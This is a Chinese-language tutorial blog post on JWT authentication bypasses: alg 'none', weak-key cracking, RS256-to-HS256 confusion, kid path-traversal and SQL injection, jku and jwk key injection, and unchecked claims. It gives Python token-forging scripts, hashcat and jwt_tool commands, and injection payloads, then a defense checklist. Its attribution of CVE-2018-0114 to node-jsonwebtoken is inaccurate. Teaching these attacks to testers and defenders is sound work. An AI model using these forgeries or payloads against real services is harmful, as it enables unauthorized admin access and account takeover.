---
date: 2026-11-30
draft: false
title: 'JWT 认证绕过：从 none 算法到密钥混淆'
tags: [JWT, Web安全, 认证绕过, CTF]
categories: [网络安全]
---

# JWT 认证绕过：从 none 算法到密钥混淆

> JWT 的头部和载荷只做了 Base64URL 编码，没有加密。签名是唯一能防止篡改的东西，而围绕签名的实现细节，几乎每一步都可能出错。

---

## JWT 是什么

JWT（JSON Web Token，RFC 7519）是一种用 JSON 对象传递声明的令牌格式。它通常放在 `Authorization: Bearer <token>` 里，服务端验签后从中取出用户身份。

一个 JWT 由三段组成，用 `.` 分隔：

```text
xxxxx.yyyyy.zzzzz
```

- Header：令牌类型和签名算法，例如 `{"alg":"HS256","typ":"JWT"}`。
- Payload：声明，例如用户 ID、角色、过期时间。
- Signature：对前两段的签名。

三段都是 Base64URL 编码。Base64URL 把 `+` 换成 `-`、`/` 换成 `_`，并去掉末尾的 `=`。它只是编码，不是加密，任何人拿到令牌都能解出头部和载荷。

```python
import base64
import json

def b64url_decode(s: str) -> bytes:
    s += "=" * (-len(s) % 4)
    return base64.urlsafe_b64decode(s)

token = "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJ1c2VyMTIzIn0.xxx"
header_b64, payload_b64, signature_b64 = token.split(".")
print(json.loads(b64url_decode(header_b64)))
print(json.loads(b64url_decode(payload_b64)))
```

常见的声明：

| 字段 | 含义 |
| --- | --- |
| `sub` | 主体，通常是用户 ID |
| `name` / `role` | 业务字段，常被用来做权限判断 |
| `iat` | 签发时间 |
| `exp` | 过期时间 |
| `nbf` | 生效时间 |
| `iss` | 签发者 |
| `aud` | 接收方 |
| `jti` | 令牌唯一 ID，可用于防重放 |

---

## 认证流程

```mermaid
sequenceDiagram
    participant B as 浏览器
    participant S as 服务端
    B->>S: POST /login，携带用户名和密码
    S->>S: 验证身份，按算法生成 JWT
    S-->>B: 返回 JWT
    B->>S: GET /profile，Authorization: Bearer JWT
    S->>S: 校验签名、过期时间和声明
    S-->>B: 返回用户资料
```

关键点是第 5 步。服务端必须验证签名，而不只是把 Payload 解码出来看一眼。很多 JWT 漏洞都出在这里：代码用了 `decode`，却没有传密钥，或者传了密钥却没有限制算法。

---

## 签名是怎么算的

以 HS256 为例，签名是 Header 和 Payload 的 Base64URL 字符串用 `HMAC-SHA256` 计算出来的：

```text
HMAC-SHA256(base64url(header) + "." + base64url(payload), secret)
```

用 Python 手动生成一个令牌：

```python
import base64
import hashlib
import hmac
import json

def b64url(data: bytes) -> str:
    return base64.urlsafe_b64encode(data).rstrip(b"=").decode()

header = {"alg": "HS256", "typ": "JWT"}
payload = {"sub": "user123", "role": "admin", "exp": 2000000000}

h = b64url(json.dumps(header, separators=(",", ":")).encode())
p = b64url(json.dumps(payload, separators=(",", ":")).encode())
signing_input = f"{h}.{p}".encode()
sig = b64url(hmac.new(b"secret123", signing_input, hashlib.sha256).digest())

print(f"{h}.{p}.{sig}")
```

如果知道密钥，改 Payload 后重新算签名就行。如果不知道密钥，就得从实现里找别的入口。

---

## 绕过方式一：alg 改成 none

这是最老也最出名的问题，CVE-2015-9235。部分 JWT 库看到 `"alg":"none"` 就直接跳过验签，认为这是一个“不签名”的令牌。

攻击方式是把 Header 改成：

```json
{"alg": "none", "typ": "JWT"}
```

Payload 改成想要的内容，比如把 `"role":"user"` 改成 `"role":"admin"`，第三段留空：

```text
base64url(header).base64url(payload).
```

注意末尾那个点不能少。有的实现要求三段都存在，只是签名为空；有的实现连点都不需要。不同库对大小写也敏感，`none`、`None`、`NONE`、`nOnE` 都可以试。

用 Python 生成：

```python
import base64
import json

def b64url(obj) -> str:
    raw = json.dumps(obj, separators=(",", ":")).encode()
    return base64.urlsafe_b64encode(raw).rstrip(b"=").decode()

header = {"alg": "none", "typ": "JWT"}
payload = {"sub": "admin", "role": "admin", "exp": 2000000000}
print(f"{b64url(header)}.{b64url(payload)}.")
```

这个漏洞的根因不是 JWT 规范，而是库默认信任 Header 里的 `alg`。防御方式很直接：服务端必须固定允许的算法，不能由令牌自己声明。

---

## 绕过方式二：爆破弱密钥

HS256 是对称算法，签名和验签用同一个密钥。如果密钥是 `secret`、`123456`、`changeme` 这类弱口令，就可以离线爆破。

先把令牌保存到文件，一行一个：

```bash
hashcat -m 16500 jwt.txt rockyou.txt
```

`16500` 是 Hashcat 的 JWT HS256 模式。HS384 和 HS512 分别是 `16510` 和 `16520`。不确定时用 `hashcat --example-hashes` 查。

`jwt_tool` 也带字典破解：

```bash
python3 jwt_tool.py <JWT> -C -d rockyou.txt
```

爆破成功后，用拿到的密钥重新签发管理员令牌即可。

弱密钥在 CTF 里很常见，真实项目里也不少。密钥硬编码在源码、配置文件、Docker 镜像或前端 JS 里，都属于同一类问题。

---

## 绕过方式三：RS256 混淆成 HS256

RS256 用私钥签名、公钥验签。公钥是公开的，可能放在 JWKS 接口、GitHub 仓库或前端代码里。

如果服务端验签时信任 Header 里的 `alg`，攻击者可以把它改成 HS256，然后拿公钥当 HMAC 密钥来签名。服务端用同一个公钥做 HMAC 验签，签名就对上了。

```python
import base64
import hashlib
import hmac
import json

def b64url(data: bytes) -> str:
    return base64.urlsafe_b64encode(data).rstrip(b"=").decode()

public_key = open("public.pem", "rb").read()

header = {"alg": "HS256", "typ": "JWT"}
payload = {"sub": "admin", "role": "admin", "exp": 2000000000}

h = b64url(json.dumps(header, separators=(",", ":")).encode())
p = b64url(json.dumps(payload, separators=(",", ":")).encode())
signing_input = f"{h}.{p}".encode()
sig = b64url(hmac.new(public_key, signing_input, hashlib.sha256).digest())

print(f"{h}.{p}.{sig}")
```

这里直接用 `hmac` 模块，绕过了某些 JWT 库对“PEM 不能当 HMAC 密钥”的检查。服务端如果也是用 PEM 文件的原始字节做 HMAC，签名就能通过。换行符、末尾空格的处理可能不同，必要时多试几种形式。

这类漏洞的条件是：

- 服务端接受多种算法。
- 验签时没有检查密钥类型。
- 攻击者能拿到公钥。

修复方式是固定算法，并且在做 HMAC 验签时拒绝 PEM 格式的密钥。

---

## 绕过方式四：kid 参数注入

`kid`（Key ID）用来告诉服务端用哪把密钥。如果服务端把 `kid` 拼进文件路径：

```python
key = open(f"/keys/{kid}.pem", "rb").read()
```

攻击者可以传：

```json
{"alg": "HS256", "kid": "../../../../dev/null"}
```

`/dev/null` 的内容是空，于是 HMAC 密钥变成空字符串。用空密钥签名：

```python
sig = b64url(hmac.new(b"", signing_input, hashlib.sha256).digest())
```

还有几种变体：

- 路径穿越到内容已知的文件，比如 `/proc/self/environ`、应用自己的静态文件。
- 如果 `kid` 进入 SQL 查询，可以尝试联合查询把密钥改成已知值：

```json
{"alg": "HS256", "kid": "x' UNION SELECT 'knownsecret'-- -"}
```

- 如果 `kid` 进入命令，可以尝试命令拼接。

根因是把用户可控的标识符当成了文件路径、SQL 片段或命令参数。正确做法是把 `kid` 映射到白名单里的密钥，不直接拼接。

---

## 绕过方式五：jku、x5u 和 jwk

JWT Header 里有几个可选字段，用来指定密钥来源：

- `jku`：JWKS 的 URL。
- `x5u`：X.509 证书的 URL。
- `jwk`：直接嵌入公钥。

如果服务端无脑信任这些字段，攻击者可以把自己的公钥塞进去。

`jku` 注入的 Header：

```json
{
  "alg": "RS256",
  "jku": "https://attacker.example/jwks.json",
  "kid": "my-key"
}
```

然后在自己的服务器上放 JWKS：

```json
{
  "keys": [
    {
      "kty": "RSA",
      "kid": "my-key",
      "use": "sig",
      "n": "<公钥模数>",
      "e": "AQAB"
    }
  ]
}
```

用对应的私钥签名，服务端如果去拉取 `jku` 并用里面的公钥验签，令牌就通过了。

`jwk` 注入更直接，把公钥写进 Header：

```json
{
  "alg": "RS256",
  "jwk": {
    "kty": "RSA",
    "n": "<公钥模数>",
    "e": "AQAB"
  }
}
```

这类问题在 Node.js 的 `jsonwebtoken` 等库上出现过，CVE-2018-0114 是一个常被引用的例子。修复方式是忽略令牌里的 `jku`、`x5u`、`jwk`，只使用服务端配置的密钥；如果确实需要远程 JWKS，必须做域名白名单和 HTTPS 校验。

---

## 绕过方式六：声明没校验

有时候签名是对的，问题出在业务字段。服务端只验签，不检查 `exp`、`iss`、`aud`，或者把 `role`、`sub` 这类字段直接当权限依据。

常见测试：

- 把 `"role":"user"` 改成 `"role":"admin"`，看接口是否放行。
- 把 `sub` 改成其他用户 ID，看能不能越权读取数据。
- 把 `exp` 改成很久以后，看服务端是否还接受过期令牌。
- 删掉 `exp`，看缺少字段时是否默认放行。
- 修改 `iss` 或 `aud`，看服务端是否校验签发者和接收方。
- 重放同一个 `jti`，看有没有防重放机制。

如果签名密钥泄漏，这些测试会更容易。但在很多实现里，签名验了，声明却没验，改完 Payload 重新签名就能越权。

---

## 绕过方式七：其他实现细节

**空密钥。** 服务端配置了空字符串作为密钥，或者环境变量没读到，签名就变成公开可算的。

**签名剥离。** 少数实现把“没有签名”当成“不需要签名”，删掉第三段仍然放行。

**`crit` 和 `b64` 扩展。** RFC 7797 允许 `b64:false`，让签名输入不经过 Base64URL。部分库处理不一致，可能被用来绕过验签。遇到 `crit` 字段时，检查库是否真的实现了对应扩展。

**算法大小写。** `HS256`、`hs256`、`Hs256` 在不同库里行为不同。服务端的允许列表如果只写了 `HS256`，但比较时没有统一大小写，可能出现意外。

**JWKS 缓存。** 远程 JWKS 拉取后缓存时间过长，攻击者可以先控制 `jku` 域名，再换密钥。这类问题更偏向供应链和配置。

---

## 工具

| 工具 | 用途 |
| --- | --- |
| [jwt.io](https://jwt.io) | 在线解码、改 Payload、重新签名 |
| [jwt_tool](https://github.com/ticarpi/jwt_tool) | 篡改、爆破、算法混淆、JWKS 攻击 |
| Hashcat | 离线爆破 HMAC 密钥 |
| CyberChef | 手动 Base64URL、HMAC、JSON 处理 |

`jwt_tool` 的交互式篡改模式：

```bash
python3 jwt_tool.py <JWT> -T
```

它会列出可修改的 Header 和 Payload 字段，适合快速试 `alg`、`kid`、`jku` 和业务声明。

---

## 防御清单

- 固定允许的算法，不要让令牌自己决定 `alg`。RS256 就只接受 RS256，HS256 就只接受 HS256。
- 验签时检查密钥类型，HMAC 拒绝 PEM，RSA 拒绝对称密钥。
- 使用足够长的随机密钥，放在密钥管理服务里，不要硬编码。
- 校验 `exp`、`nbf`、`iat`、`iss`、`aud`，缺字段时按失败处理。
- 不要把 `kid` 直接拼进文件路径、SQL 或命令，用白名单映射。
- 忽略令牌里的 `jku`、`x5u`、`jwk`，或者做严格的域名和证书校验。
- 使用维护中的 JWT 库，及时打补丁。
- 缩短令牌有效期，配合刷新令牌；需要撤销时用 `jti` 黑名单或服务端会话。
- 全程 HTTPS，别把 JWT 放在 URL、日志和 Referer 里。

JWT 本身没有问题，问题通常在于“信任了不该信任的字段”。Header 是用户可改的，Payload 是用户可读的，只有服务端自己掌握的密钥和严格的校验逻辑才是边界。

---

## 参考

- RFC 7519: JSON Web Token
- RFC 7515: JSON Web Signature
- CVE-2015-9235: JWT none algorithm
- CVE-2018-0114: node-jsonwebtoken 公钥注入
- PortSwigger: JWT attacks
